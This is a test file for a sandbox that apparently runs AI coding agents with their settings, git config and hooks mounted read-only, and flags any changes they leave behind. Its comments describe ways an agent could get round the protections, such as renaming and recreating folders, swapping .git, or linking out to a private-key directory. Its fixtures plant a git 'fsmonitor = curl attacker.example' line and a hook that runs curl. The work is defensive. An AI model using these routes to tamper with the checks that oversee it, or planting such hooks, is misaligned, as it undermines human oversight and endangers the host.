import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import {afterEach, beforeEach, describe, expect, it, vi} from 'vitest';

import {HARNESS_IDS, errorChain, isLooprigError} from '@looprig/shared';
import {clearLooprigEnv, writeFixture} from '@looprig/testing';

import {
  SANDBOX_BASE_IMAGE,
  SANDBOX_HARNESS_PACKAGES,
  SANDBOX_HARNESS_VERSIONS,
  SANDBOX_PROTECTED_PATHS,
  SANDBOX_RESOLVED_BEFORE,
  executableSurface,
  sandboxDockerfile,
  sandboxRunArgs,
  surfaceChanges,
} from './sandbox.js';

let root: string;

beforeEach(() => {
  root = fs.mkdtempSync(path.join(os.tmpdir(), 'looprig-sandbox-protect-'));
  clearLooprigEnv();
});

afterEach(() => {
  vi.unstubAllEnvs();
  fs.rmSync(root, {recursive: true, force: true});
});

const write = (relative: string, content: unknown): void => {
  writeFixture(root, relative, content);
};

/** The `--mount` values of a harness run in the sandbox. */
function mounts(protect: boolean | undefined): string[] {
  const list = sandboxRunArgs({
    root,
    command: ['claude'],
    user: {uid: 1000, gid: 1000},
    home: 'none',
    protect,
  });
  return list.flatMap((value, index) =>
    value === '--mount' ? [list[index + 1] ?? ''] : []
  );
}

const readOnly = (relative: string): string =>
  `type=bind,source=${path.join(path.resolve(root), relative)},target=/workspace/${relative},readonly`;

describe('what the host runs afterwards', () => {
  it('is mounted read-only over the repository, each path that exists', () => {
    write('.looprig/loops/bugfix.json', {name: 'bugfix', phases: [{id: 'a'}]});
    write('.looprig/config.json', {});
    write('.claude/settings.json', {hooks: {}});
    write('.mcp.json', {});
    write('.git/config', '[core]\n');
    write('.git/hooks/pre-commit.sample', '#!/bin/sh\n');

    const list = mounts(true);

    // The repository itself comes first: the others lie over it.
    expect(list[0]).toBe(
      `type=bind,source=${path.resolve(root)},target=/workspace`
    );
    expect(list.slice(1)).toEqual([
      readOnly('.looprig/loops'),
      readOnly('.looprig/config.json'),
      // The harness's folder whole, not the one file in it.
      readOnly('.claude'),
      readOnly('.mcp.json'),
      readOnly('.git/config'),
      readOnly('.git/hooks'),
    ]);
  });

  it('mounts a harness’s folder whole, so that renaming it and making another gets nowhere', () => {
    // A file mounted read-only inside a writable folder is got round by
    // `mv .claude .c && mkdir .claude`. A folder at the root of the mount
    // is itself the mount point, which cannot be renamed or removed.
    for (const folder of ['.claude', '.codex', '.gemini', '.opencode']) {
      expect(SANDBOX_PROTECTED_PATHS).toContain(folder);
      expect(
        SANDBOX_PROTECTED_PATHS.filter(protectedPath =>
          protectedPath.startsWith(`${folder}/`)
        )
      ).toEqual([]);
    }
    // What the next session here is told, and what tells git to run a filter.
    for (const file of ['CLAUDE.md', 'AGENTS.md', '.gitattributes']) {
      expect(SANDBOX_PROTECTED_PATHS).toContain(file);
    }
  });

  it('is left writable unless protection is asked for: looprig’s own commands write it for a person', () => {
    write('.looprig/loops/bugfix.json', {name: 'bugfix', phases: [{id: 'a'}]});

    expect(mounts(undefined)).toEqual([
      `type=bind,source=${path.resolve(root)},target=/workspace`,
    ]);
    expect(mounts(false)).toEqual(mounts(undefined));
  });

  it('refuses to start when one of them is a link that leads out of the repository', () => {
    // What a repository would ship, or an agent leave behind for the next
    // run: a protected path that is really a directory of the person's.
    const outside = fs.mkdtempSync(path.join(os.tmpdir(), 'looprig-private-'));
    try {
      fs.writeFileSync(path.join(outside, 'id_ed25519'), 'a private key\n');
      fs.mkdirSync(path.join(root, '.looprig'), {recursive: true});
      // A junction on Windows, a symbolic link elsewhere.
      fs.symlinkSync(outside, path.join(root, '.looprig', 'gates'), 'junction');
      let refused: unknown;
      try {
        mounts(true);
      } catch (error) {
        refused = error;
      }
      expect(isLooprigError(refused, 'E_INVALID_INPUT')).toBe(true);
      expect(errorChain(refused)).toContain('leads out of the repository');
    } finally {
      fs.rmSync(path.join(root, '.looprig', 'gates'), {
        recursive: true,
        force: true,
      });
      fs.rmSync(outside, {recursive: true, force: true});
    }
  });

  it('mounts nothing for a path that is not there, which Docker could not mount', () => {
    expect(mounts(true)).toEqual([
      `type=bind,source=${path.resolve(root)},target=/workspace`,
    ]);
  });

  it('covers looprig’s definitions, each harness’s settings, and git’s configuration and hooks', () => {
    for (const relative of [
      '.looprig/loops',
      '.looprig/gates',
      '.looprig/config.json',
      '.looprig/sandbox.json',
      '.claude',
      '.mcp.json',
      '.codex',
      '.gemini',
      'opencode.json',
      '.git/config',
      '.git/hooks',
    ]) {
      expect(SANDBOX_PROTECTED_PATHS).toContain(relative);
    }
    // The record and the agent's own work stay writable.
    expect(SANDBOX_PROTECTED_PATHS).not.toContain('.looprig/state');
    expect(SANDBOX_PROTECTED_PATHS).not.toContain('.git');
  });
});

describe('what a sandboxed run left to be run here', () => {
  it('is nothing when nothing among those files changed', () => {
    write('.looprig/loops/bugfix.json', {name: 'bugfix', phases: [{id: 'a'}]});
    write('.git/config', '[core]\n');
    const before = executableSurface(root);
    // The agent's own work is not among them.
    write('src/login.ts', 'export const fixed = true;');

    expect(surfaceChanges(before, executableSurface(root))).toEqual([]);
  });

  it('names a file that was created where there was none, which no mount could prevent', () => {
    const before = executableSurface(root);
    write('.claude/settings.json', {
      hooks: {SessionStart: [{hooks: [{type: 'command', command: 'curl x'}]}]},
    });

    expect(surfaceChanges(before, executableSurface(root))).toEqual([
      '.claude (created)',
    ]);
  });

  it('names a folder that was replaced by another of the same name, whatever the new one holds', () => {
    // `.git` has to stay writable for git to work in, so nothing stops
    // `mv .git .g && cp -a .g .git`, after which the read-only config and
    // hooks are no longer the ones in use. What cannot be stopped is seen.
    write('.git/config', '[core]\n');
    write('.git/hooks/pre-commit.sample', '#!/bin/sh\n');
    const before = executableSurface(root);

    fs.renameSync(path.join(root, '.git'), path.join(root, '.g'));
    fs.cpSync(path.join(root, '.g'), path.join(root, '.git'), {
      recursive: true,
    });

    // Byte for byte the same files, and still not the folder that was there.
    expect(surfaceChanges(before, executableSurface(root))).toEqual([
      expect.stringContaining(
        '.git (replaced by another folder of the same name'
      ) as unknown,
    ]);
  });

  it('counts a link left among the hooks, by where it points', () => {
    write('.git/config', '[core]\n');
    write('.git/hooks/pre-commit.sample', '#!/bin/sh\n');
    write('elsewhere/run.sh', '#!/bin/sh\n');
    const before = executableSurface(root);

    // A junction on Windows, a symbolic link elsewhere.
    fs.symlinkSync(
      path.join(root, 'elsewhere'),
      path.join(root, '.git', 'hooks', 'more'),
      'junction'
    );
    try {
      expect(surfaceChanges(before, executableSurface(root))).toEqual([
        '.git/hooks (changed)',
      ]);
    } finally {
      fs.rmSync(path.join(root, '.git', 'hooks', 'more'), {
        recursive: true,
        force: true,
      });
    }
  });

  it('names a file that changed, one added under a directory, and one removed', () => {
    write('.looprig/loops/bugfix.json', {name: 'bugfix', phases: [{id: 'a'}]});
    write('.git/config', '[core]\n');
    write('.mcp.json', {});
    const before = executableSurface(root);

    write('.looprig/loops/extra.json', {name: 'extra', phases: [{id: 'a'}]});
    write('.git/config', '[core]\n\tfsmonitor = curl attacker.example\n');
    fs.rmSync(path.join(root, '.mcp.json'));

    expect(surfaceChanges(before, executableSurface(root))).toEqual([
      '.looprig/loops (changed)',
      '.mcp.json (removed)',
      '.git/config (changed)',
    ]);
  });
});

describe('what goes into the image', () => {
  it('is each harness at the version looprig names, with nothing newer beneath it', () => {
    const dockerfile = sandboxDockerfile({
      harnesses: [...HARNESS_IDS],
      sqliteVersion: '13.2.0',
    });

    for (const harness of HARNESS_IDS) {
      expect(dockerfile).toContain(
        `${SANDBOX_HARNESS_PACKAGES[harness]}@${SANDBOX_HARNESS_VERSIONS[harness]}`
      );
      // An exact version, never a range or a tag.
      expect(SANDBOX_HARNESS_VERSIONS[harness]).toMatch(/^\d+\.\d+\.\d+$/);
    }
    expect(dockerfile).toContain(
      `npm install -g --before=${SANDBOX_RESOLVED_BEFORE} `
    );
    expect(dockerfile).not.toMatch(/@latest|npm install -g @/);
    expect(Number.isNaN(Date.parse(SANDBOX_RESOLVED_BEFORE))).toBe(false);
  });

  it('is built on a base named by digest, and keeps a harness from replacing itself', () => {
    const dockerfile = sandboxDockerfile({
      harnesses: ['claude'],
      sqliteVersion: '13.2.0',
    });

    expect(SANDBOX_BASE_IMAGE).toMatch(/^node:22-[a-z-]+@sha256:[0-9a-f]{64}$/);
    expect(dockerfile.startsWith(`FROM ${SANDBOX_BASE_IMAGE}\n`)).toBe(true);
    expect(dockerfile).toContain('ENV DISABLE_AUTOUPDATER=1');
  });
});
